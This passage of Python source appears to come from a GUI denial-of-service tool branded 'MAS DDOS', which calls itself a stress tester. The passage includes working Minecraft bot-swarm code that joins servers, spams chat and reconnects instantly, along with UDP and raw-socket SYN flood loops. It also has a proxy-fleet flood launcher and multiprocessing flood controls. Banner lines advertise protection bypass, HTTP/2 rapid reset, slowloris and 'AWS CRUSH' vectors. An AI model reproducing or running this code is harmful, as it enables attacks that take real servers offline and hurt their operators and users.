            proto = self._next_proto()
            s     = None
            joined = False

            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
                s.settimeout(5.0)
                s.connect((self._ip, self._port))

                hs    = _mc_hs(self._host, self._port, 2, proto)
                login = _mc_login(name, proto)
                s.sendall(hs + login)

                with self._lock:
                    self.connected   += 1
                    self.total_joins += 1
                    joins = self.total_joins
                self._record_join()
                joined = True

                # skin waste — send resource pack negotiation right after join
                if self._skin_waste:
                    try: s.sendall(_mc_resource_pack_pkt())
                    except OSError: pass

                if self._log_cb and (joins <= 50 or joins % 500 == 0):
                    with self._lock: c = self.connected
                    self._log_cb(
                        f"[MC] ✔ BOT-{idx:04d} ({name}) proto={proto} "
                        f"| active={c} total={joins}",
                        MC_GREEN)

                # hold / keepalive / chat loop
                s.settimeout(1.0)
                deadline = (time.monotonic() + hold_s) if hold_s > 0 else None
                buf = b""
                chat_tick = time.monotonic()

                while not self._stop.is_set():
                    if deadline and time.monotonic() >= deadline:
                        break

                    # chat spam — every 2–5 seconds
                    if self._chat_spam and time.monotonic() - chat_tick > random.uniform(2.0, 5.0):
                        msg = self._chat_text if self._chat_text else random.choice(_MC_CHAT_MSGS)
                        try:
                            s.sendall(_mc_make_chat_pkt(msg))
                            with self._lock: self.total_chat += 1
                        except OSError: break
                        chat_tick = time.monotonic()

                    try:
                        chunk = s.recv(2048)
                        if not chunk: break
                        buf += chunk
                        self._handle_server_packets(s, buf, proto)
                        if len(buf) > 8192: buf = buf[-4096:]
                    except socket.timeout:
                        # keepalive ack
                        try:
                            payload = struct.pack("!q", int(time.time()*1000) & 0x7FFFFFFFFFFFFFFF)
                            s.sendall(_mc_pkt(0x0F, payload))
                        except OSError: break
                    except OSError: break

            except (OSError, ConnectionRefusedError, TimeoutError):
                with self._lock: self.total_fails += 1
            finally:
                if s:
                    try: s.close()
                    except: pass
                if joined:
                    with self._lock:
                        if self.connected > 0: self.connected -= 1
                        self.total_kicks += 1
                        kicks = self.total_kicks; c = self.connected
                    if self._log_cb and (kicks <= 20 or kicks % 1000 == 0):
                        self._log_cb(
                            f"[MC] ✘ BOT-{idx:04d} kicked | active={c} disc={kicks}",
                            RED)

            # reconnect delay — storm mode = instant re-queue
            if not self._stop.is_set():
                if self._storm_mode:
                    pass   # no sleep — instant reconnect
                else:
                    time.sleep(random.uniform(0.02, 0.15))

    @staticmethod
    def _handle_server_packets(sock, buf, proto):
        """Best-effort keepalive + packet parser."""
        try:
            i = 0
            while i < len(buf):
                length = 0; shift = 0; j = i
                while j < len(buf):
                    b = buf[j]; j += 1
                    length |= (b & 0x7F) << shift
                    shift  += 7
                    if not (b & 0x80): break
                    if shift > 35: return
                if j + length > len(buf): break
                pkt_data = buf[j:j+length]; i = j + length
                if not pkt_data: continue
                pid = 0; shift = 0; k = 0
                while k < len(pkt_data):
                    b = pkt_data[k]; k += 1
                    pid |= (b & 0x7F) << shift
                    shift += 7
                    if not (b & 0x80): break
                # keepalive response — covers all known version packet ids
                if pid in (0x1F, 0x21, 0x26, 0x23, 0x24, 0x33, 0x00):
                    payload = pkt_data[k:]
                    try: sock.sendall(_mc_pkt(pid, payload))
                    except OSError: return
        except Exception: pass

    # ── udp flood ─────────────────────────────────────────────────────────────
    def _udp_loop(self):
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.setblocking(False)
            pool = [os.urandom(1400) for _ in range(512)]
            idx  = 0
            while not self._stop.is_set():
                try:
                    s.sendto(pool[idx & 511], (self._ip, self._port))
                    with self._lock: self.total_udp += 1
                except (BlockingIOError, OSError): pass
                idx += 1
            s.close()
        except Exception: pass

    # ── syn flood ─────────────────────────────────────────────────────────────
    def _syn_loop(self):
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_RAW,
                                 socket.IPPROTO_RAW)
            sock.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
            sock.setblocking(False)
            while not self._stop.is_set():
                try:
                    pkt = _pf_syn(self._ip, self._port)
                    sock.sendto(pkt, (self._ip, 0))
                    with self._lock: self.total_syn += 1
                except (BlockingIOError, OSError, PermissionError): pass
            sock.close()
        except (PermissionError, OSError): pass


MC_SWARM = MCBotSwarm()


class App:
    def __init__(self,root):
        self.root=root; self.running=False
        self._t0=0.0; self._dur=30; self._pkt_limit=0
        self._glow_step=0; self._pulse_p=False
        self._sel_mode="both"; self._gov_cpu=GOV_CPU_TARGET
        self._else_mode="both"
        self._proxy_stop_ev=None
        self._proxy_row_frames=[]  # list of (frame, proxy) for toggle rows

        root.title("MAS DDOS v13 — WORLD-CLASS STRESS TESTER")
        root.configure(bg=BG); root.resizable(True,True); root.minsize(1300,850)

        F=tkfont.Font
        self.fm =F(family="Consolas",size=9)
        self.fm2=F(family="Consolas",size=10)
        self.fl =F(family="Consolas",size=8)
        self.fs2=F(family="Consolas",size=12,weight="bold")
        self.ft =F(family="Consolas",size=20,weight="bold")
        self.fb =F(family="Consolas",size=10,weight="bold")
        self.fsc=F(family="Consolas",size=7)
        self.ftag=F(family="Consolas",size=8,weight="bold")
        self.ft2=F(family="Consolas",size=11,weight="bold")
        self.fprx=F(family="Consolas",size=9)
        self.fprxb=F(family="Consolas",size=9,weight="bold")

        self._build_header()
        self._build_ui()
        self._glow_tick()
        self._poll()
        self._sys_poll()
        self._proxy_refresh_tick()
        self._ll("MAS DDOS v15 — WORLD-CLASS STRESS TESTER  |  79+ VECTORS  |  PID ENGINE + WATCHDOG  |  HEALTH MONITOR","b")
        self._ll("8 bypass vectors | DomainTracker live re-resolution | H2 rapid reset | QUIC | slowloris | RUDY | TLS | HTTP pipeline","g2")
        self._ll("Load proxy.txt in PROXY tab → enable/disable each → fire PROXY FLOOD","c")
        self._ll("Ctrl+M=MAX V10  Ctrl+A=ADAPTIVE  Ctrl+D=AWS CRUSH  Ctrl+B=BYPASS  |  v12: 🛡 Anti DDOS Protection tab","r2")
        root.bind("<Control-m>",lambda e:self._launch_max_v10())
        root.bind("<Control-M>",lambda e:self._launch_max_v10())
        root.bind("<Control-a>",lambda e:self._launch_adaptive())
        root.bind("<Control-A>",lambda e:self._launch_adaptive())
        root.bind("<Control-d>",lambda e:self._launch_aws_crush())
        root.bind("<Control-D>",lambda e:self._launch_aws_crush())
        root.bind("<Control-b>",lambda e:self._launch_bypass())
        root.bind("<Control-B>",lambda e:self._launch_bypass())

    # ── gradient animated header v11 ─────────────────────────────────────────
    def _build_header(self):
        tk.Frame(self.root,bg=ORANGE,height=3).pack(fill="x")
        hc=tk.Canvas(self.root,height=82,bd=0,highlightthickness=0,bg=BG)
        hc.pack(fill="x"); self._hc=hc

        def _draw(e=None):
            hc.delete("hdr_static")
            w=hc.winfo_width() or 1300
            _draw_gradient_h(hc,0,0,w,82,"#1a0a00","#080808",60)
            _draw_gradient_h(hc,0,0,w//3,82,"#2e1500","#1a0a00",30)
            hc.create_polygon(0,0,250,0,180,82,0,82,fill="#1f0d00",outline="",tags="hdr_static")
            hc.create_line(0,81,w,81,fill=BORDER_HI,tags="hdr_static")
            hc.create_line(0,2,w//2,2,fill=ORANGE,width=2,tags="hdr_static")
            # shadow text
            hc.create_text(21,14,anchor="nw",text="MAS",font=self.ft,fill="#3a1500",tags="hdr_static")
            hc.create_text(20,13,anchor="nw",text="MAS",font=self.ft,fill=ORANGE,tags="hdr_static")
            hc.create_text(21+95,14,anchor="nw",text=" DDOS",font=self.ft,fill="#1a0a00",tags="hdr_static")
            hc.create_text(20+95,13,anchor="nw",text=" DDOS",font=self.ft,fill=WHITE,tags="hdr_static")
            # version badge
            hc.create_rectangle(w-120,10,w-10,36,fill="#1a0a00",outline=ORANGE,tags="hdr_static")
            hc.create_text(w-65,23,text="v13  APEX BEAST",fill=ORANGE,font=self.fl,tags="hdr_static")
            # subtitle
            px_count=len(PROXY_MGR.proxies())
            px_live=sum(1 for p in PROXY_MGR.proxies() if p.status=="LIVE")
            hc.create_text(22,60,anchor="nw",
                text=f"MULTIPROCESSING ENGINE  ·  DYNAMIC GOVERNOR  ·  40+ VECTORS  ·  PROXY FLEET: {px_count} loaded / {px_live} live",
                font=self.fsc,fill=GREY_HI,tags="hdr_static")
            self._hdr_w=w

        hc.bind("<Configure>",_draw); self.root.after(60,_draw)
        self._hdr_draw=_draw
        tk.Frame(self.root,bg=BORDER,height=1).pack(fill="x")

    def _glow_tick(self):
        self._glow_step=(self._glow_step+1)%80
        t=self._glow_step/80.0
        try:
            hc=self._hc; w=getattr(self,"_hdr_w",1300)
            hc.delete("glow")
            for i,ox in enumerate([w-140,w-158,w-176,w-194]):
                a=0.4+0.6*math.sin((t+i*0.18)*2*math.pi)
                rv=int(0x44+(0xff-0x44)*a); gv=int(0x1a*a); bv=int(0x55*a)
                col=f"#{rv:02x}{gv:02x}{bv:02x}"
                hc.create_oval(ox-5,10,ox+5,22,fill=col,outline="",tags="glow")
            lx=int(w*0.15+w*0.3*abs(math.sin(t*math.pi)))
            hc.create_line(int(w*0.15),64,lx,64,fill=ORANGE_DIM,width=1,tags="glow")
        except Exception: pass
        self.root.after(50,self._glow_tick)

    # ── tabs ──────────────────────────────────────────────────────────────────
    def _build_ui(self):
        style=ttk.Style(); style.theme_use("default")
        style.configure("Dark.TNotebook",background=BG,borderwidth=0)
        style.configure("Dark.TNotebook.Tab",background=BG3,foreground=WHITE,
                        font=("Consolas",9,"bold"),padding=[12,4])
        style.map("Dark.TNotebook.Tab",background=[("selected",BG2)],foreground=[("selected",ORANGE)])
        self.nb=ttk.Notebook(self.root,style="Dark.TNotebook"); self.nb.pack(fill="both",expand=True)

        self.tab_proxy=tk.Frame(self.nb,bg=BG);  self.nb.add(self.tab_proxy, text="  🌐 PROXY  ")
        self.tab_mp   =tk.Frame(self.nb,bg=BG);  self.nb.add(self.tab_mp,   text="  MP FLOOD  ")
        self.tab_int  =tk.Frame(self.nb,bg=BG);  self.nb.add(self.tab_int,  text="  INTENSITY  ")
        self.tab_dom  =tk.Frame(self.nb,bg=BG);  self.nb.add(self.tab_dom,  text="  DOMAIN DDOSer  ")
        self.tab_else =tk.Frame(self.nb,bg=BG);  self.nb.add(self.tab_else, text="  ELSE OPTIONS  ")
        self.tab_ip   =tk.Frame(self.nb,bg=BG);  self.nb.add(self.tab_ip,   text="  IP DDOSer  ")
        self.tab_mc   =tk.Frame(self.nb,bg=BG);  self.nb.add(self.tab_mc,   text="  ⛏ MC BOTS  ")

        self._build_proxy_tab()
        self._build_mp_tab()
        self._build_intensity_tab()
        self._build_domain_tab()
        self._build_else_tab()
        self._build_ip_tab()
        self._build_mc_tab()
        # ── v12: Anti DDOS Protection tab ────────────────────────────────────
        self.tab_bypass=tk.Frame(self.nb,bg=BG); self.nb.add(self.tab_bypass,text="  🛡 Anti DDOS Protection  ")
        self._build_anti_bypass_tab()

        # shared log
        tk.Frame(self.root,bg=BORDER,height=1).pack(fill="x")
        lh=tk.Frame(self.root,bg=BG2,pady=4,padx=18); lh.pack(fill="x")
        tk.Label(lh,text="LIVE OUTPUT",bg=BG2,fg=GREY_HI,font=self.fsc).pack(side="left")
        self._bots_bar=tk.Label(lh,text="BOTS/PROCS: 0",bg=BG2,fg=GREEN_BRIGHT,font=self.fsc)
        self._bots_bar.pack(side="left",padx=16)
        self._gov_bar=tk.Label(lh,text="GOV: OFF",bg=BG2,fg=GREY_HI,font=self.fsc)
        self._gov_bar.pack(side="left",padx=8)
        self._proxy_status_bar=tk.Label(lh,text="PROXY: —",bg=BG2,fg=PROXY_ON,font=self.fsc)
        self._proxy_status_bar.pack(side="left",padx=8)
        tk.Button(lh,text="CLR",bg=BG3,fg=GREY_HI,relief="flat",bd=0,font=self.fl,
                  padx=6,pady=1,command=self._clr).pack(side="right")
        lf=tk.Frame(self.root,bg=BG); lf.pack(fill="both",expand=True)
        self.log=tk.Text(lf,bg=BG,fg=CYAN,font=self.fm,insertbackground=WHITE,
                         selectbackground=BORDER,relief="flat",bd=0,padx=16,pady=8,
                         state="disabled",wrap="none")
        sb=tk.Scrollbar(lf,command=self.log.yview,bg=BG2,troughcolor=BG,activebackground=BORDER)
        self.log.configure(yscrollcommand=sb.set)
        sb.pack(side="right",fill="y"); self.log.pack(side="left",fill="both",expand=True)
        for tag,col in [("w",WHITE),("g",GREEN),("g2",GREEN_BRIGHT),("r",RED),("r2",RED_BRIGHT),
                        ("o",ORANGE),("o2",ORANGE_HI),("c",CYAN),("gr",GREY_HI),("y",YELLOW),
                        ("p",PURPLE),("mc",MC_GREEN),("b",BLUE),("nk",NUKE_COL),("fb",BENCH_COL),
                        ("tl",TLS_COL),("dn",DNS_COL),("sl",SLOW_COL),("ic",ICMP_COL),
                        ("um",ULTRA_COL),("up",ULTRAPLUS_COL),("md",MODE_COL),
                        ("am",AMBER),("pk",PINK),("gd",GOLD),("px",PROXY_ON),("pxl",PROXY_LIVE),
                        ("pxd",PROXY_DEAD),("pxt",PROXY_TEST)]:
            self.log.tag_configure(tag,foreground=col)

    # ══════════════════════════════════════════════════════════════════════════
    #  PROXY TAB
    # ══════════════════════════════════════════════════════════════════════════
    def _build_proxy_tab(self):
        p=self.tab_proxy

        # ── top bar ──────────────────────────────────────────────────────────
        top=tk.Frame(p,bg=BG2,pady=8,padx=14); top.pack(fill="x")
        tk.Label(top,text="PROXY FLEET",bg=BG2,fg=PROXY_ON,font=self.fs2).pack(side="left",padx=(0,16))

        tk.Button(top,text="📂 Load proxy.txt",bg=BG3,fg=PROXY_ON,relief="flat",bd=0,
                  font=self.fb,padx=10,pady=6,cursor="hand2",
                  activebackground=BG4,activeforeground=WHITE,
                  command=self._proxy_load).pack(side="left",padx=(0,6))
        tk.Button(top,text="🔄 Reload",bg=BG3,fg=GREY_HI,relief="flat",bd=0,
                  font=self.fb,padx=8,pady=6,cursor="hand2",
                  activebackground=BG4,activeforeground=WHITE,
                  command=self._proxy_reload).pack(side="left",padx=(0,6))
        tk.Button(top,text="✅ Enable All",bg=BG3,fg=PROXY_LIVE,relief="flat",bd=0,
                  font=self.fb,padx=8,pady=6,cursor="hand2",
                  activebackground=BG4,activeforeground=WHITE,
                  command=lambda:self._proxy_set_all(True)).pack(side="left",padx=(0,4))
        tk.Button(top,text="⬛ Disable All",bg=BG3,fg=RED,relief="flat",bd=0,
                  font=self.fb,padx=8,pady=6,cursor="hand2",
                  activebackground=BG4,activeforeground=WHITE,
                  command=lambda:self._proxy_set_all(False)).pack(side="left",padx=(0,4))
        tk.Button(top,text="🔍 Test All",bg=BG3,fg=PROXY_TEST,relief="flat",bd=0,
                  font=self.fb,padx=8,pady=6,cursor="hand2",
                  activebackground=BG4,activeforeground=WHITE,
                  command=self._proxy_test_all).pack(side="left",padx=(0,16))

        # stat labels
        self._px_total_lbl=tk.Label(top,text="TOTAL: 0",bg=BG2,fg=GREY_HI,font=self.fl)
        self._px_total_lbl.pack(side="left",padx=4)
        self._px_live_lbl=tk.Label(top,text="LIVE: 0",bg=BG2,fg=PROXY_LIVE,font=self.fl)
        self._px_live_lbl.pack(side="left",padx=4)
        self._px_dead_lbl=tk.Label(top,text="DEAD: 0",bg=BG2,fg=PROXY_DEAD,font=self.fl)
        self._px_dead_lbl.pack(side="left",padx=4)
        self._px_enabled_lbl=tk.Label(top,text="ENABLED: 0",bg=BG2,fg=PROXY_ON,font=self.fl)
        self._px_enabled_lbl.pack(side="left",padx=4)

        tk.Frame(p,bg=BORDER,height=1).pack(fill="x")

        # ── proxy flood controls ──────────────────────────────────────────────
        fc=tk.Frame(p,bg=BG3,pady=8,padx=14); fc.pack(fill="x")
        tk.Label(fc,text="PROXY FLOOD",bg=BG3,fg=ORANGE,font=self.ftag).pack(side="left",padx=(0,16))

        tk.Label(fc,text="TARGET",bg=BG3,fg=GREY_HI,font=self.fl).pack(side="left")
        self.vprx_host=tk.StringVar(value="")
        tk.Entry(fc,textvariable=self.vprx_host,bg=BG4,fg=WHITE,insertbackground=WHITE,
                 relief="flat",bd=0,font=self.fm2,width=22).pack(side="left",padx=(4,8),ipady=3)

        tk.Label(fc,text="PORT",bg=BG3,fg=GREY_HI,font=self.fl).pack(side="left")
        self.vprx_port=tk.StringVar(value="80")
        tk.Entry(fc,textvariable=self.vprx_port,bg=BG4,fg=WHITE,insertbackground=WHITE,
                 relief="flat",bd=0,font=self.fm2,width=6).pack(side="left",padx=(4,8),ipady=3)

        tk.Label(fc,text="MODE",bg=BG3,fg=GREY_HI,font=self.fl).pack(side="left")
        self.vprx_mode=tk.StringVar(value="http")
        om=ttk.Combobox(fc,textvariable=self.vprx_mode,values=["http","tls","slow"],
                        state="readonly",width=7,font=self.fm2)
        om.pack(side="left",padx=(4,8))

        tk.Label(fc,text="THREADS/PROXY",bg=BG3,fg=GREY_HI,font=self.fl).pack(side="left")
        self.vprx_thr=tk.StringVar(value="8")
        tk.Entry(fc,textvariable=self.vprx_thr,bg=BG4,fg=WHITE,insertbackground=WHITE,
                 relief="flat",bd=0,font=self.fm2,width=4).pack(side="left",padx=(4,12),ipady=3)

        self._prx_fire_btn=tk.Button(fc,text="⚡ PROXY FLOOD",bg=PROXY_ON,fg=BG,
                                     font=self.fb,relief="flat",bd=0,padx=14,pady=6,
                                     cursor="hand2",activebackground=CYAN,activeforeground=BG,
                                     command=self._launch_proxy_flood)
        self._prx_fire_btn.pack(side="left",padx=(0,6))
        self._prx_stop_btn=tk.Button(fc,text="■ STOP",bg="#3a1500",fg="#888",
                                     font=self.fb,relief="flat",bd=0,padx=10,pady=6,
                                     cursor="hand2",state="disabled",
                                     command=self._stop_proxy_flood)
        self._prx_stop_btn.pack(side="left")
        self._prx_stat_lbl=tk.Label(fc,text="IDLE",bg=BG3,fg=GREY_HI,font=self.ft2)
        self._prx_stat_lbl.pack(side="left",padx=12)

        tk.Frame(p,bg=BORDER,height=1).pack(fill="x")

        # ── column headers ────────────────────────────────────────────────────
        hdr=tk.Frame(p,bg=BG4,pady=4,padx=10); hdr.pack(fill="x")
        for txt,w,anchor in [("ON/OFF",6,"center"),("TYPE",7,"center"),
                              ("HOST:PORT",28,"w"),("STATUS",9,"center"),
                              ("LATENCY",9,"center"),("PKTS SENT",12,"e"),
                              ("ERRORS",9,"e")]:
            tk.Label(hdr,text=txt,bg=BG4,fg=GREY_HI,font=self.ftag,
                     width=w,anchor=anchor).pack(side="left",padx=2)

        tk.Frame(p,bg=BORDER_HI,height=1).pack(fill="x")

        # ── scrollable proxy list ─────────────────────────────────────────────
        outer=tk.Frame(p,bg=BG); outer.pack(fill="both",expand=True)
        self._prx_canvas=tk.Canvas(outer,bg=BG,bd=0,highlightthickness=0)
        prx_sb=tk.Scrollbar(outer,orient="vertical",command=self._prx_canvas.yview,
                             bg=BG3,troughcolor=BG2,width=8)
        self._prx_canvas.configure(yscrollcommand=prx_sb.set)
        prx_sb.pack(side="right",fill="y"); self._prx_canvas.pack(side="left",fill="both",expand=True)
        self._prx_inner=tk.Frame(self._prx_canvas,bg=BG)
        self._prx_win=self._prx_canvas.create_window((0,0),window=self._prx_inner,anchor="nw")
        self._prx_inner.bind("<Configure>",lambda e:(
            self._prx_canvas.configure(scrollregion=self._prx_canvas.bbox("all")),
            self._prx_canvas.itemconfig(self._prx_win,width=self._prx_canvas.winfo_width())))
        self._prx_canvas.bind("<Configure>",lambda e:
            self._prx_canvas.itemconfig(self._prx_win,width=e.width))

        self._proxy_path=""

    def _proxy_build_rows(self):
        """Rebuild all proxy rows in the scrollable list."""
        for w in self._prx_inner.winfo_children():
            w.destroy()
        self._proxy_row_frames=[]
        for px in PROXY_MGR.proxies():
            self._proxy_add_row(px)
        self._proxy_update_counts()
        if hasattr(self,"_hdr_draw"): self.root.after(0,self._hdr_draw)

    def _proxy_add_row(self,px:ProxyEntry):
        row=tk.Frame(self._prx_inner,bg=BG2,pady=2,padx=6); row.pack(fill="x",pady=1)
        px._row_widgets={}

        # ON/OFF toggle
        var=tk.BooleanVar(value=px.enabled)
        def _toggle(p=px,v=var):
            p.enabled=v.get()
            _lbl=p._row_widgets.get("toggle_lbl")
            if _lbl:
                _lbl.config(text="ON " if p.enabled else "OFF",
                            fg=PROXY_ON if p.enabled else PROXY_OFF)
            self._proxy_update_counts()
        cb=tk.Checkbutton(row,variable=var,bg=BG2,selectcolor=BG3,
                          activebackground=BG2,command=_toggle,
                          cursor="hand2")
        cb.pack(side="left",padx=(0,2))
        tgl=tk.Label(row,text="ON " if px.enabled else "OFF",
                     bg=BG2,fg=PROXY_ON if px.enabled else PROXY_OFF,
                     font=self.fprxb,width=4,anchor="center")
        tgl.pack(side="left",padx=(0,6))
        px._row_widgets["toggle_var"]=var
        px._row_widgets["toggle_lbl"]=tgl

        # type
        tk.Label(row,text=px.kind.upper(),bg=BG2,fg=CYAN,font=self.fprxb,width=7,anchor="center").pack(side="left",padx=2)

        # host:port
        auth=f"{px.user}@" if px.user else ""
        tk.Label(row,text=f"{auth}{px.host}:{px.port}",bg=BG2,fg=WHITE,font=self.fprx,
                 width=28,anchor="w").pack(side="left",padx=2)

        # status
        status_lbl=tk.Label(row,text=px.status,bg=BG2,
                            fg=PROXY_LIVE if px.status=="LIVE" else PROXY_DEAD if px.status=="DEAD" else PROXY_TEST if px.status=="TESTING" else GREY_HI,
                            font=self.fprxb,width=9,anchor="center")
        status_lbl.pack(side="left",padx=2)
        px._row_widgets["status"]=status_lbl

        # latency
        lat_lbl=tk.Label(row,text=f"{px.latency_ms:.0f}ms" if px.latency_ms else "—",
                         bg=BG2,fg=GREEN_BRIGHT if px.latency_ms and px.latency_ms<200 else YELLOW,
                         font=self.fprx,width=9,anchor="center")
        lat_lbl.pack(side="left",padx=2)
        px._row_widgets["latency"]=lat_lbl

        # pkts
        pkt_lbl=tk.Label(row,text="0",bg=BG2,fg=ORANGE,font=self.fprx,width=12,anchor="e")
        pkt_lbl.pack(side="left",padx=2)
        px._row_widgets["pkts"]=pkt_lbl

        # errors
        err_lbl=tk.Label(row,text="0",bg=BG2,fg=RED,font=self.fprx,width=9,anchor="e")
        err_lbl.pack(side="left",padx=2)
        px._row_widgets["errors"]=err_lbl

        # test button
        def _test_one(p=px):
            def _run():
                with p._lock: old=p.status; p.status="TESTING"
                self.root.after(0,lambda:self._proxy_update_row(p))
                p.check(timeout=5.0)
                self.root.after(0,lambda:self._proxy_update_row(p))
            threading.Thread(target=_run,daemon=True).start()
        tk.Button(row,text="TEST",bg=BG3,fg=PROXY_TEST,relief="flat",bd=0,
                  font=self.fl,padx=4,pady=2,cursor="hand2",command=_test_one).pack(side="right",padx=(0,4))

        self._proxy_row_frames.append((row,px))

    def _proxy_update_row(self,px:ProxyEntry):
        """Update a single proxy row's dynamic labels."""
        w=px._row_widgets
        if not w: return
        try:
            sc=PROXY_LIVE if px.status=="LIVE" else PROXY_DEAD if px.status=="DEAD" else PROXY_TEST if px.status=="TESTING" else GREY_HI
            if "status" in w: w["status"].config(text=px.status,fg=sc)
            if "latency" in w:
                lc=GREEN_BRIGHT if px.latency_ms and px.latency_ms<200 else YELLOW
                w["latency"].config(text=f"{px.latency_ms:.0f}ms" if px.latency_ms else "—",fg=lc)
            if "pkts" in w: w["pkts"].config(text=f"{px.packets_sent:,}")
            if "errors" in w: w["errors"].config(text=f"{px.errors:,}")
        except Exception: pass

    def _proxy_refresh_tick(self):
        """Lightweight per-second refresh of proxy row stats."""
        for _,px in self._proxy_row_frames:
            self._proxy_update_row(px)
        self._proxy_update_counts()
        self.root.after(1000,self._proxy_refresh_tick)

    def _proxy_update_counts(self):
        proxies=PROXY_MGR.proxies()
        total=len(proxies)
        live=sum(1 for px in proxies if px.status=="LIVE")
        dead=sum(1 for px in proxies if px.status=="DEAD")
        enabled=sum(1 for px in proxies if px.enabled)
        try:
            self._px_total_lbl.config(text=f"TOTAL: {total}")
            self._px_live_lbl.config(text=f"LIVE: {live}")
            self._px_dead_lbl.config(text=f"DEAD: {dead}")
            self._px_enabled_lbl.config(text=f"ENABLED: {enabled}")
            self._proxy_status_bar.config(text=f"PROXY: {enabled} on | {live} live | {total} total")
        except Exception: pass

    def _proxy_load(self):
        path=filedialog.askopenfilename(
            title="Load proxy.txt",
            filetypes=[("Text files","*.txt"),("All files","*.*")])
        if not path: return
        self._proxy_path=path
        PROXY_MGR.load(path)
        self.root.after(0,self._proxy_build_rows)

    def _proxy_reload(self):
        if not self._proxy_path:
            self._ll("[PROXY] no file loaded yet — use 📂 Load","r2"); return
        PROXY_MGR.load(self._proxy_path)
        self.root.after(0,self._proxy_build_rows)

    def _proxy_set_all(self,state:bool):
        for px in PROXY_MGR.proxies():
            px.enabled=state
            w=px._row_widgets
            if w:
                try:
                    w["toggle_var"].set(state)
                    w["toggle_lbl"].config(text="ON " if state else "OFF",
                                           fg=PROXY_ON if state else PROXY_OFF)
                except: pass
        self._proxy_update_counts()

    def _proxy_test_all(self):
        def _run():
            self._ll(f"[PROXY] testing {len(PROXY_MGR.proxies())} proxies...",PROXY_TEST)
            PROXY_MGR.check_all(on_update=lambda px:self.root.after(0,lambda:self._proxy_update_row(px)))
            self._ll("[PROXY] check complete",PROXY_LIVE)
            self._proxy_update_counts()
        threading.Thread(target=_run,daemon=True).start()

    def _launch_proxy_flood(self):
        if self.running: self._ll("[!] session already running","r2"); return
        host=self.vprx_host.get().strip()
        if not host: self._ll("[PROXY] no target host","r2"); return
        try: port=int(self.vprx_port.get()); thr=max(1,int(self.vprx_thr.get()))
        except Exception as e: self._ll(f"[!] {e}","r2"); return
        mode=self.vprx_mode.get()
        enabled=PROXY_MGR.enabled_proxies()
        if not enabled: self._ll("[PROXY] no enabled proxies","r2"); return
        self.running=True; self._t0=time.monotonic()
        self._proxy_stop_ev=threading.Event()
        self._prx_fire_btn.config(state="disabled")
        self._prx_stop_btn.config(state="normal",bg=RED,fg=WHITE)
        self._prx_stat_lbl.config(text=f"FIRING → {len(enabled)} PROXIES",fg=PROXY_ON)
        self._ll(f"[PROXY] FLOOD → {host}:{port} | {mode.upper()} | {len(enabled)} proxies × {thr} threads",PROXY_ON)
        stop=self._proxy_stop_ev

        def on_tick(el,pkts,errs,live,total):
            self.root.after(0,lambda:self._prx_stat_lbl.config(
                text=f"▶ {el:.0f}s | PKTS: {pkts:,} | ERR: {errs:,} | LIVE: {live}/{total}",fg=PROXY_LIVE))

        def on_done():
            self.root.after(0,self._fin_proxy)

        threading.Thread(target=self._proxy_flood_runner,
                         args=(host,port,mode,thr,stop,on_tick,on_done),daemon=True).start()

    def _proxy_flood_runner(self,host,port,mode,thr,stop,on_tick,on_done):
        run_proxy_flood(host,port,mode,thr,stop,on_tick)
        on_done()

    def _stop_proxy_flood(self):
        if self._proxy_stop_ev: self._proxy_stop_ev.set()

    def _fin_proxy(self):
        self.running=False
        self._prx_fire_btn.config(state="normal")
        self._prx_stop_btn.config(state="disabled",bg="#3a1500",fg="#888")
        self._prx_stat_lbl.config(text="DONE",fg=YELLOW)

    # ── MP FLOOD tab ──────────────────────────────────────────────────────────
    def _build_mp_tab(self):
        p=self.tab_mp
        sp=tk.Frame(p,bg=BG2,pady=10,padx=18); sp.pack(fill="x")
        tk.Label(sp,text="MULTIPROCESSING FLOOD",bg=BG2,fg=ORANGE,font=self.fsc
                 ).grid(row=0,column=0,columnspan=12,sticky="w",pady=(0,6))

        def lbl(t,r,c): tk.Label(sp,text=t,bg=BG2,fg=GREY_HI,font=self.fl).grid(row=r,column=c,sticky="w",padx=(0,4),pady=2)
        def ent(v,r,c,w=14):
            e=tk.Entry(sp,textvariable=v,bg=BG3,fg=WHITE,insertbackground=WHITE,
                       relief="flat",bd=0,font=self.fm2,width=w)
            e.grid(row=r,column=c,sticky="w",padx=(0,10),pady=2,ipady=3); return e

        lbl("TARGET IP/DOMAIN",1,0); self.vip=tk.StringVar(value=""); ent(self.vip,1,1,22)
        lbl("PORT",1,2); self.vpo=tk.StringVar(value="80"); ent(self.vpo,1,3,6)
        lbl("PROCESSES",1,4); self.vproc=tk.StringVar(value=str(max(2,(os.cpu_count()or 4)//2))); ent(self.vproc,1,5,5)
        lbl("THREADS/PROC",1,6); self.vthr=tk.StringVar(value="8"); ent(self.vthr,1,7,5)
        lbl("DURATION s",1,8); self.vdur=tk.StringVar(value="0"); ent(self.vdur,1,9,6)
        lbl("PAYLOAD B",2,0); self.vpsz=tk.StringVar(value="1400"); ent(self.vpsz,2,1,8)
        for lv,vl in [("64",64),("1400",1400),("MAX",MAX_PAYLOAD)]:
            tk.Button(sp,text=lv,bg=BG3,fg=CYAN,relief="flat",bd=0,font=self.fl,padx=4,pady=1,
                      command=lambda v=vl:self.vpsz.set(str(v))).grid(row=2,column=2+[64,1400,MAX_PAYLOAD].index(vl),sticky="w",padx=1)
        lbl("GOV CPU%",2,5)
        self.vgov=tk.StringVar(value=str(GOV_CPU_TARGET)); ent(self.vgov,2,6,5)
        lbl("RAM%",2,7); self.vram=tk.StringVar(value="99"); ent(self.vram,2,8,5)

        cf=tk.Frame(sp,bg=BG2); cf.grid(row=3,column=0,columnspan=12,sticky="w",pady=4)
        self.vcpu=tk.BooleanVar(value=False); self.vramb=tk.BooleanVar(value=False)
        self.vadapt=tk.BooleanVar(value=False)
        for txt,var in [("PEG CPU",self.vcpu),("RAM BOMB",self.vramb),("ADAPTIVE GOV",self.vadapt)]:
            tk.Checkbutton(cf,text=txt,variable=var,bg=BG2,fg=GREY_HI,selectcolor=BG3,
                           activebackground=BG2,activeforeground=ORANGE,font=self.fl).pack(side="left",padx=(0,16))

        tk.Frame(p,bg=BORDER,height=1).pack(fill="x")
        mhdr=tk.Frame(p,bg=BG3,pady=4,padx=18); mhdr.pack(fill="x")
